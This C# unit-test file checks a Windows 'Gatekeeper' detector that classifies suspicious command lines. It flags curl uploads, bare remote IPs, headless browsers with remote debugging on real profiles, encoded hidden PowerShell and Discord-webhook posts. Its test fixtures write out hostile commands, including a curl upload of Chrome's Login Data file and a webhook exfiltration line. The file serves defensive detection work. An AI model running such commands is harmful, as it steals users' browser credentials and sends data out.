// Unit tests for the Gatekeeper's command-line rules (Gate.CheckCommand / Gate.UsesRealProfile).
// Built together with src\gatekeeper.cs by tests\test-gate-rules.ps1; exits 1 on any failure.
// Cases marked "seen" are false alarms that really happened on 2026-12-11..19 (gate.log).
using System;
using System.Linq;

static class GateTests
{
    static int failed, passed;

    static void Check(string name, bool ok)
    {
        if (ok) { passed++; Console.WriteLine("PASS  " + name); }
        else { failed++; Console.WriteLine("FAIL  " + name); }
    }

    static Gate.Verdict Run(string name, string cmd, bool browser = false, Gate.PInfo parent = null)
    {
        var v = new Gate.Verdict();
        var p = new Gate.PInfo { Name = name, Path = @"C:\Program Files\X\" + name, Cmd = cmd };
        v.Target = p;
        if (parent != null) v.Chain.Add(parent);
        Gate.CheckCommand(v, p, browser, true, parent, path => false);
        return v;
    }

    static bool Has(Gate.Verdict v, string text) { return v.Strong.Concat(v.Medium).Any(s => s.IndexOf(text, StringComparison.OrdinalIgnoreCase) >= 0); }

    static Gate.PInfo Parent(string name, string path) { return new Gate.PInfo { Name = name, Path = path, Cmd = "\"" + path + "\"" }; }

    static int Main()
    {
        const string Edge = "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" ";

        // --- uploads: only curl's upper-case -T / -F count -------------------------------------
        var v = Run("node.exe", "node \"C:\\proj\\node_modules\\eslint\\bin\\eslint.js\" src -f json");
        Check("seen: eslint -f json is not an upload", !Has(v, "uploads"));
        Check("curl -f (fail on error) is not an upload", !Has(Run("curl.exe", "curl -f -sS https://example.com/api"), "uploads"));
        Check("curl -F form upload is an upload", Has(Run("curl.exe", "curl -F \"file=@C:\\notes.txt\" https://example.com/u"), "uploads data"));
        Check("curl -T upload-file is an upload", Has(Run("curl.exe", "curl -T report.zip https://example.com/put"), "uploads data"));
        Check("curl --data-binary @file is an upload", Has(Run("curl.exe", "curl --data-binary @dump.bin https://example.com"), "uploads data"));
        v = Run("curl.exe", "curl -F \"f=@C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\" https://example.com");
        Check("uploading Login Data is strong", v.Strong.Any(s => s.Contains("sensitive file")));

        // --- bare IPs: loopback is this PC ------------------------------------------------------
        Check("seen: http://127.0.0.1 is not a bare remote IP", !Has(Run("opera.exe", "opera.exe -noautoupdate -- \"http://127.0.0.1:50623/\"", true), "bare IP"));
        Check("http://0.0.0.0 is not a bare remote IP", !Has(Run("node.exe", "node x.js http://0.0.0.0:3000"), "bare IP"));
        Check("http://45.13.2.1 is a bare remote IP", Has(Run("curl.exe", "curl http://45.13.2.1/x"), "bare IP"));
        Check("http://127.evil.com is not loopback-exempt (no IP)", !Has(Run("curl.exe", "curl http://127.evil.com/"), "bare IP"));

        // --- headless / remote-debugging browsers ----------------------------------------------
        var impeccable = Parent("impeccable.exe", @"C:\Users\CUBE\.impeccable\bin\0.1.51\impeccable.exe");
        v = Run("msedge.exe", Edge + "--headless=new --remote-debugging-port=0 --user-data-dir=C:\\Users\\CUBE\\AppData\\Local\\Temp\\puppeteer_dev_profile-AbC1", true, impeccable);
        Check("seen: headless Edge with a temp profile is not strong", v.Strong.Count == 0);
        Check("seen: headless Edge with a temp profile alone does not prompt", !v.Prompt);
        v = Run("msedge.exe", Edge + "--headless=new --remote-debugging-port=0 --user-data-dir=C:\\Users\\CUBE\\Desktop\\hellodoc\\.taste-skill\\chrome-check\\run-19380-mxikzmzj", true, impeccable);
        Check("seen: taste-skill headless check does not prompt", !v.Prompt);

        var stealer = Parent("svc.exe", @"C:\Users\CUBE\AppData\Roaming\svc.exe");
        v = Run("msedge.exe", Edge + "--headless --remote-debugging-port=9222", true, stealer);
        Check("headless Edge on the default (real) profile is strong", v.Strong.Any(s => s.Contains("real profile")));
        v = Run("msedge.exe", Edge + "--remote-debugging-port=9222 --user-data-dir=\"C:\\Users\\CUBE\\AppData\\Local\\Microsoft\\Edge\\User Data\"", true, stealer);
        Check("remote debugging on Edge's real User Data folder is strong", v.Strong.Any(s => s.Contains("real profile")));
        v = Run("opera.exe", "opera.exe --remote-debugging-port=9222 --user-data-dir=\"C:\\Users\\CUBE\\AppData\\Roaming\\Opera Software\\Opera GX Stable\"", true, stealer);
        Check("remote debugging on Opera's real profile is strong", v.Strong.Count > 0);

        var fakeNode = Parent("node.exe", @"C:\Users\CUBE\AppData\Local\Temp\x\node.exe");
        v = Run("msedge.exe", Edge + "--headless --remote-debugging-port=9222", true, fakeNode);
        Check("an unsigned node.exe in Temp is not a trusted dev parent", v.Strong.Count > 0);
        var realNode = Parent("node.exe", @"C:\Program Files\nodejs\node.exe");
        v = Run("msedge.exe", Edge + "--headless --remote-debugging-port=9222", true, realNode);
        Check("node.exe in Program Files is a trusted dev parent", v.Strong.Count == 0);

        Check("UsesRealProfile: none given -> real", Gate.UsesRealProfile(Edge + "--headless"));
        Check("UsesRealProfile: Chrome User Data with trailing slash -> real", Gate.UsesRealProfile("chrome.exe --user-data-dir=\"C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\\""));
        Check("UsesRealProfile: temp dir -> separate", !Gate.UsesRealProfile(Edge + "--user-data-dir=C:\\Temp\\pw-123"));

        // --- unchanged strong signals ----------------------------------------------------------
        Check("encoded PowerShell is strong", Run("powershell.exe", "powershell -w hidden -enc SQBFAFgA").Strong.Count > 0);
        Check("Discord webhook is strong", Run("curl.exe", "curl -d @x https://discord.com/api/webhooks/1/abc").Strong.Count > 0);

        Console.WriteLine();
        Console.WriteLine(passed + " passed, " + failed + " failed");
        return failed == 0 ? 0 : 1;
    }
}
